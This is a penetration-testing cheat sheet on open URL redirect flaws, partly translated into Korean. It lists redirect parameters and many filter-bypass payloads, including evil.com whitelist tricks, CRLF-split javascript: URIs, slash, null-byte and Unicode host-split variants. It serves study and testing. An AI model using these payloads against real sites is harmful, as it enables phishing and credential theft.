# Open URL Redirect

> Un-validated redirects and forwards는 웹 애플리케이션이 신뢰할 수 없는 입력에 포함된 URL로 요청을 전달할 때 발생합니다. 해당 URL이 악성 사이트를 가리키도록 변경되면 phishing으로 사용자의 인증 정보가 유출될 수 있습니다. 변경된 링크에도 원래 사이트와 같은 서버 이름이 표시되므로 사용자는 링크를 더 쉽게 신뢰할 수 있습니다. 또한 애플리케이션의 접근 제어 검사를 통과한 요청이 원래 접근 권한이 없는 기능으로 전달되는 문제도 발생할 수 있습니다.

## Summary

* [Methodology](#methodology)
    * [HTTP Redirection Status Code](#http-redirection-status-code)
    * [Redirect Methods](#redirect-methods)
        * [Path-based Redirects](#path-based-redirects)
        * [JavaScript-based Redirects](#javascript-based-redirects)
        * [Common Query Parameters](#common-query-parameters)
    * [Filter Bypass](#filter-bypass)
* [Labs](#labs)
* [References](#references)

## Methodology

An open redirect vulnerability occurs when a web application or server uses unvalidated, user-supplied input to redirect users to other sites. This can allow an attacker to craft a link to the vulnerable site which redirects to a malicious site of their choosing.

Attackers can leverage this vulnerability in phishing campaigns, session theft, or forcing a user to perform an action without their consent.

**Example**: 사용자가 링크를 클릭하면 미리 저장해 둔 선호 홈페이지로 자동 이동하는 기능이 있는 웹 애플리케이션을 가정해 보겠습니다. 이 기능은 다음과 같이 구현할 수 있습니다.

```ps1
https://example.com/redirect?url=https://userpreferredsite.com
```

An attacker could exploit an open redirect here by replacing the `userpreferredsite.com` with a link to a malicious website. They could then distribute this link in a phishing email or on another website. When users click the link, they're taken to the malicious website.

## HTTP Redirection Status Code

3으로 시작하는 HTTP Redirection 상태 코드는 요청을 완료하려면 클라이언트가 추가 작업을 해야 한다는 뜻입니다. 자주 쓰이는 상태 코드는 다음과 같습니다.

* [300 Multiple Choices](https://httpstatuses.com/300) - 요청에 대한 응답이 여러 개일 수 있으므로 클라이언트가 그중 하나를 선택해야 합니다.
* [301 Moved Permanently](https://httpstatuses.com/301) - 요청한 리소스가 Location 헤더에 지정된 URL로 영구적으로 이동했습니다. 이후의 모든 요청에는 새 URI를 사용해야 합니다.
* [302 Found](https://httpstatuses.com/302) - 요청한 리소스가 Location 헤더에 지정된 URL로 일시적으로 이동했습니다. 301과 달리 리소스의 위치가 임시로 바뀌었음을 나타냅니다.
* [303 See Other](https://httpstatuses.com/303) - 서버는 클라이언트가 다른 URI에 GET 요청을 보내 리소스를 가져오도록 안내할 때 이 응답을 보냅니다.
* [304 Not Modified](https://httpstatuses.com/304) - 캐시를 사용할 때 쓰이는 응답입니다. 응답 내용에 변경이 없으므로 클라이언트는 캐시에 저장된 응답을 계속 사용할 수 있습니다.
* [305 Use Proxy](https://httpstatuses.com/305) -  요청한 리소스에 접근하려면 Location 헤더에 지정된 프록시를 거쳐야 합니다.
* [307 Temporary Redirect](https://httpstatuses.com/307) - 요청한 리소스가 Location 헤더에 지정된 URL로 일시적으로 이동했습니다. 이후 요청에는 계속 원래 URI를 사용해야 합니다.
* [308 Permanent Redirect](https://httpstatuses.com/308) - 리소스가 Location 헤더에 지정된 URL로 영구적으로 이동했습니다. 이후 요청에는 새 URI를 사용해야 합니다. 301과 비슷하지만 HTTP 메서드를 변경할 수 없습니다.

## Redirect Methods

### Path-based Redirects

Instead of query parameters, redirection logic may rely on the path:

* Using slashes in URLs: `https://example.com/redirect/http://malicious.com`
* Injecting relative paths: `https://example.com/redirect/../http://malicious.com`

### JavaScript-based Redirects

If the application uses JavaScript for redirects, attackers may manipulate script variables:

**Example**:

```js
var redirectTo = "http://trusted.com";
window.location = redirectTo;
```

**Payload**: `?redirectTo=http://malicious.com`

### Common Query Parameters

```powershell
?checkout_url={payload}
?continue={payload}
?dest={payload}
?destination={payload}
?go={payload}
?image_url={payload}
?next={payload}
?redir={payload}
?redirect_uri={payload}
?redirect_url={payload}
?redirect={payload}
?return_path={payload}
?return_to={payload}
?return={payload}
?returnTo={payload}
?rurl={payload}
?target={payload}
?url={payload}
?view={payload}
/{payload}
/redirect/{payload}
```

## Filter Bypass

* Using a whitelisted domain or keyword

    ```powershell
    www.whitelisted.com.evil.com redirect to evil.com
    ```

* Using **CRLF** to bypass "javascript" blacklisted keyword

    ```powershell
    java%0d%0ascript%0d%0a:alert(0)
    ```

* Using "`//`" and "`////`" to bypass "http" blacklisted keyword

    ```powershell
    //google.com
    ////google.com
    ```

* Using "https:" to bypass "`//`" blacklisted keyword

    ```powershell
    https:google.com
    ```

* Using "`\/\/`" to bypass "`//`" blacklisted keyword

    ```powershell
    \/\/google.com/
    /\/google.com/
    ```

* Using "`%E3%80%82`" to bypass "." blacklisted character

    ```powershell
    /?redir=google。com
    //google%E3%80%82com
    ```

* Using null byte "`%00`" to bypass blacklist filter

    ```powershell
    //google%00.com
    ```

* Using HTTP Parameter Pollution

    ```powershell
    ?next=whitelisted.com&next=google.com
    ```

* Using "@" character. [Common Internet Scheme Syntax](https://datatracker.ietf.org/doc/html/rfc1738)

    ```powershell
    //<user>:<password>@<host>:<port>/<url-path>
    http://www.theirsite.com@yoursite.com/
    ```

* Creating folder as their domain

    ```powershell
    http://www.yoursite.com/http://www.theirsite.com/
    http://www.yoursite.com/folder/www.folder.com
    ```

* Using "`?`" character, browser will translate it to "`/?`"

    ```powershell
    http://www.yoursite.com?http://www.theirsite.com/
    http://www.yoursite.com?folder/www.folder.com
    ```

* Host/Split Unicode Normalization

    ```powershell
    https://evil.c℀.example.com . ---> https://evil.ca/c.example.com
    http://a.com／X.b.com
    ```

## Labs

* [Root Me - HTTP - Open redirect](https://www.root-me.org/fr/Challenges/Web-Serveur/HTTP-Open-redirect)
* [PortSwigger - DOM-based open redirection](https://portswigger.net/web-security/dom-based/open-redirection/lab-dom-open-redirection)

## References

* [Host/Split Exploitable Antipatterns in Unicode Normalization - Jonathan Birch - August 3, 2019](https://web.archive.org/web/20190819081715/https://i.blackhat.com/USA-19/Thursday/us-19-Birch-HostSplit-Exploitable-Antipatterns-In-Unicode-Normalization.pdf)
* [Open Redirect Cheat Sheet - PentesterLand - November 2, 2018](https://web.archive.org/web/20190719012735/https://pentester.land/cheatsheets/2018/11/02/open-redirect-cheatsheet.html)
* [Open Redirect Vulnerability - s0cket7 - August 15, 2018](https://web.archive.org/web/20180816184136/https://s0cket7.com/open-redirect-vulnerability/)
* [Open-Redirect-Payloads - Predrag Cujanović - April 24, 2017](https://github.com/cujanovic/Open-Redirect-Payloads)
* [Unvalidated Redirects and Forwards Cheat Sheet - OWASP - February 28, 2024](https://web.archive.org/web/20130423163025/https://www.owasp.org/index.php/Unvalidated_Redirects_and_Forwards_Cheat_Sheet)
* [You do not need to run 80 reconnaissance tools to get access to user accounts - Stefano Vettorazzi (@stefanocoding) - May 16, 2019](https://gist.github.com/stefanocoding/8cdc8acf5253725992432dedb1c9c781)
